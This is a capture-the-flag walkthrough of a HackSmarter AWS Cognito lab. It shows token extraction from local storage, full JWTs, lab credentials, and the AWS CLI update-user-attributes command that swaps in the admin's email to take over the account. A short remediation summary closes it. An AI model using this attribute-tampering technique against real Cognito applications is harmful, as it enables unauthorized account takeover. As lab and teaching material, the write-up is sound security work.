+++
title = "Incognito - Walkthrough"
date = "2026-12-04"
author = "nvru"
description = "Walkthrough for the Incognito lab (Easy Web / AWS Cognito)."
tags = [
  "ctf",
  "walkthrough",
  "web",
  "aws",
  "cognito",
  "s3",
  "authentication",
  "jwt",
  "account-takeover",
  "aws-cli",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Web
- **Difficulty:** `Easy`
- **Target:** `http://incognito-travel-frontend-854813113079.s3-website-us-east-1.amazonaws.com`

The objective was to enumerate the web application, review its authentication flow, and assess whether an authenticated user could escalate their privileges within the identity provider.

---

## Enumeration

### The Website

After waiting a while, the site finally loaded successfully.

![Homepage](/images/hsm/incognito/01.png)

### About Page

While reviewing the **About** page, I found an email address belonging to the application administrator.

- **URL:** `http://incognito-travel-frontend-854813113079.s3-website-us-east-1.amazonaws.com/#about`

![About page](/images/hsm/incognito/03.png)

### Source Review

Checking the page source revealed that the application uses **AWS Cognito**, an Amazon Web Services service that handles user authentication and identity management for applications.

![Source using Cognito](/images/hsm/incognito/04.png)

This suggested that if valid credentials were obtained, Cognito tokens could potentially be abused depending on how the user pool was configured.

---

## Initial Access

I registered a new account using the discovered email format.

![Discovered format](/images/hsm/incognito/02.png)

- **Email:** `nvru@hacksmarter.hsm`
- **Password:** `Password123!`

![Account registration](/images/hsm/incognito/05.png)

The login was successful.

![Successful login](/images/hsm/incognito/06.png)

There was nothing useful visible on the authenticated dashboard, so I checked the browser local storage.

### Token Extraction

Local storage contained the Cognito ID and access tokens.

![Tokens in local storage](/images/hsm/incognito/07.png)

#### ID Token

```text
id_token:eyJraWQiOiJGMStsVGZzN2IzK2VjYkV5WGJYd2VqU2hsSGZjak9mdzdLSmltTlJqMUNNPSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiJlNDg4ODQ3OC1iMDMxLTcwMDAtZGNmOS0wMGE5MTZjZDc0YzkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FoTjJTd1BmOCIsImNvZ25pdG86dXNlcm5hbWUiOiJlNDg4ODQ3OC1iMDMxLTcwMDAtZGNmOS0wMGE5MTZjZDc0YzkiLCJvcmlnaW5fanRpIjoiMWE1ZjE0MjktODg5My00NGQzLTk0ZjMtNDU1YTliNjJlYzY2IiwiYXVkIjoiNWhmMWJqcTJtMWJ1MWY2MXRsbmRybTRkNWwiLCJhY3IiOiJ1cm46Y29nbml0bzpsb2E6MSIsImV2ZW50X2lkIjoiNGQ5NjU4NWQtMjhjMy00N2JkLTgxMTktMmVlMDc4NDk0MmQzIiwidG9rZW5fdXNlIjoiaWQiLCJhdXRoX3RpbWUiOjE3OTYzNjUyNjksImV4cCI6MTc5NjM2ODg2OSwiaWF0IjoxNzk2MzY1MjY5LCJqdGkiOiI0YTY1YjNjYi1iMTU4LTRkNDctYTM0Ny1iNWY5MjYxMjkwZjEiLCJlbWFpbCI6Im52cnVAaGFja3NtYXJ0ZXIuaHNtIn0.NTHj5l3-qestAVSGyblr5tw9Dx16-eul969Xraj4r1BUZKhFQS3bk1WpdsYb-mLQj4oPK9L9lysrIVrgcCmtlpRl4XIDxsjeY0A0Yaix5V9AbLZM13nHsFANmDheEzjjrAFbJIh946TXUekPWHskY8PRnsXjKMrLgWiqMldIj27xXcTIBOfL6jnVOWOj-fyeh7F3svqHRQJ8L8_BP8mvBhEuFXBSwZn-2u2Tfvyx1dGtET06Fr98YdkKUKUHdndy00rxSEygIW6y6cv-4Sjt2ITyA6fvi32VImkOhOngDuMI5OvBoelBOIWu6i2VDbUOQrY6wtxbSaMojr25dgWWUg
```

#### Access Token

```text
token:eyJraWQiOiJjR2FKZHE3RTJlMUtEL0VYaks2Mmg5MFpUTW9La0oyZE0xNE1zN1RNWk9FPSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiJlNDg4ODQ3OC1iMDMxLTcwMDAtZGNmOS0wMGE5MTZjZDc0YzkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FoTjJTd1BmOCIsImNsaWVudF9pZCI6IjVoZjFianEybTFidTFmNjF0bG5kcm00ZDVsIiwib3JpZ2luX2p0aSI6IjFhNWYxNDI5LTg4OTMtNDRkMy05NGYzLTQ1NWE5YjYyZWM2NiIsImFjciI6InVybjpjb2duaXRvOmxvYToxIiwiZXZlbnRfaWQiOiI0ZDk2NTg1ZC0yOGMzLTQ3YmQtODExOS0yZWUwNzg0OTQyZDMiLCJ0b2tlbl91c2UiOiJhY2Nlc3MiLCJzY29wZSI6ImF3cy5jb2duaXRvLnNpZ25pbi51c2VyLmFkbWluIiwiYXV0aF90aW1lIjoxNzk2MzY1MjY5LCJleHAiOjE3OTYzNjg4NjksImlhdCI6MTc5NjM2NTI2OSwianRpIjoiN2MwZjdhYTItNDZjNS00NjRlLTkwOTctMTE4Nzg3MWY0MzIwIiwidXNlcm5hbWUiOiJlNDg4ODQ3OC1iMDMxLTcwMDAtZGNmOS0wMGE5MTZjZDc0YzkifQ.pVKYhmDwe6OrdWQJ3hnS4sD4teaWTFOeXo_IIkclOHq30C5aOC2MLNJAuBQCMjxHpKomk66LA-RYH1X-pg6tjBvfQ0h2W4kpeyIO0gNzjV_if_2RlzZc5QckEoKTuw7AIsU3V786ZGpIjOYp1RYBLpy9oqqzbSGqhpOC5UyCS9fNJS2914cvtuGv3EACWuEk-Ukju_w3e3EdIvfz4VGn0G9Q1vgF-iFePNAc2KIfsMYOpBdrUAzj_VZtRP7YWbpWcHBy02ZRWKnGCNj8qMgxRLRnidfL_fpIYIvdkuryInwbCI4UCCfgrRB_lzvMfL6Ljm7c40wOnrnbqkB_BfSACw
```

I exported the access token for use with the AWS CLI.

```bash
export TOKEN=eyJraWQiOiJjR2FKZHE3RTJlMUtEL0VYaks2Mmg5MFpUTW9La0oyZE0xNE1zN1RNWk9FPSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiJlNDg4ODQ3OC1iMDMxLTcwMDAtZGNmOS0wMGE5MTZjZDc0YzkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FoTjJTd1BmOCIsImNsaWVudF9pZCI6IjVoZjFianEybTFidTFmNjF0bG5kcm00ZDVsIiwib3JpZ2luX2p0aSI6IjFhNWYxNDI5LTg4OTMtNDRkMy05NGYzLTQ1NWE5YjYyZWM2NiIsImFjciI6InVybjpjb2duaXRvOmxvYToxIiwiZXZlbnRfaWQiOiI0ZDk2NTg1ZC0yOGMzLTQ3YmQtODExOS0yZWUwNzg0OTQyZDMiLCJ0b2tlbl91c2UiOiJhY2Nlc3MiLCJzY29wZSI6ImF3cy5jb2duaXRvLnNpZ25pbi51c2VyLmFkbWluIiwiYXV0aF90aW1lIjoxNzk2MzY1MjY5LCJleHAiOjE3OTYzNjg4NjksImlhdCI6MTc5NjM2NTI2OSwianRpIjoiN2MwZjdhYTItNDZjNS00NjRlLTkwOTctMTE4Nzg3MWY0MzIwIiwidXNlcm5hbWUiOiJlNDg4ODQ3OC1iMDMxLTcwMDAtZGNmOS0wMGE5MTZjZDc0YzkifQ.pVKYhmDwe6OrdWQJ3hnS4sD4teaWTFOeXo_IIkclOHq30C5aOC2MLNJAuBQCMjxHpKomk66LA-RYH1X-pg6tjBvfQ0h2W4kpeyIO0gNzjV_if_2RlzZc5QckEoKTuw7AIsU3V786ZGpIjOYp1RYBLpy9oqqzbSGqhpOC5UyCS9fNJS2914cvtuGv3EACWuEk-Ukju_w3e3EdIvfz4VGn0G9Q1vgF-iFePNAc2KIfsMYOpBdrUAzj_VZtRP7YWbpWcHBy02ZRWKnGCNj8qMgxRLRnidfL_fpIYIvdkuryInwbCI4UCCfgrRB_lzvMfL6Ljm7c40wOnrnbqkB_BfSACw
```

---

## Privilege Escalation

### Enumerating the Current User

Using the access token, I queried my Cognito user.

```bash
aws cognito-idp get-user --region us-east-1 --access-token $TOKEN | jq
```

![Get user](/images/hsm/incognito/08.png)

### Updating the Email Attribute

The token carried the `aws.cognito.signin.user.admin` scope, which allows a user to manage their own attributes. I changed my email to the admin email discovered on the About page.

```bash
aws cognito-idp update-user-attributes --region us-east-1 \
  --access-token $TOKEN \
  --user-attributes Name=email,Value=Cory@hacksmarter.hsm | jq
```

![Update user attributes](/images/hsm/incognito/09.png)

I confirmed the email attribute had changed.

```bash
aws cognito-idp get-user --region us-east-1 --access-token $TOKEN | jq
```

![Email changed](/images/hsm/incognito/10.png)

### Admin Access

With the email now set to the administrator's address, I logged in with my original password.

- **Email:** `Cory@hacksmarter.hsm`
- **Password:** `Password123!`

The login succeeded and the application treated the account as the administrator.

![Logged in as admin](/images/hsm/incognito/11.png)

---

## Tools

| Distro                             | Install                           |
| ---------------------------------- | --------------------------------- |
| Void                               | `sudo xbps-install -S aws-cli jq` |
| Arch                               | `sudo pacman -S aws-cli-v2 jq`    |
| Debian family (Kali, Parrot, etc.) | `sudo apt install -y awscli jq`   |
| Fedora                             | `sudo dnf install -y awscli2 jq`  |

---

## Credentials

```text
nvru@hacksmarter.hsm:Password123!
Cory@hacksmarter.hsm:Password123!
```

## Summary

The application trusted the Cognito `email` attribute for identity and authorization. Because an authenticated user was allowed to update that attribute through their access token, changing it to an existing admin email resulted in account takeover. Sensitive attributes should be restricted or require verification before changes are accepted.
